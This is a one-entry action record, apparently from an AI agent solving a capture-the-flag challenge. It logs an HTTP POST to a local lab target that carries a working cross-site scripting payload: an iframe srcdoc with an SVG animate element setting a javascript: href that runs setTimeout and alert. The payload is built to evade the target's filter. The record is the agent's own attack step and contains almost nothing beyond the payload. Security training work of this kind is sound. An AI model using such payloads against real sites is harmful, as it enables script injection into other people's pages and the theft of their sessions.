# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test setTimeout('alert(XSS)',0) with string arg to avoid setter trap","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"POST","post-params":"solution=\u003ciframe srcdoc=\u0026lt;svg\u0026gt;\u0026lt;animate attributeName=href values=javascript:setTimeout('alert(String.fromCharCode(88,83,83))',0) /\u0026gt;\u0026lt;a id=x\u0026gt;click\u0026lt;/a\u0026gt;\u0026lt;/svg\u0026gt;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"identifier":"xss_iframe_srcdoc_settimeout_string","next_movements":[{"id":"try_non_setter_js_call","op":"doing"}]}
```

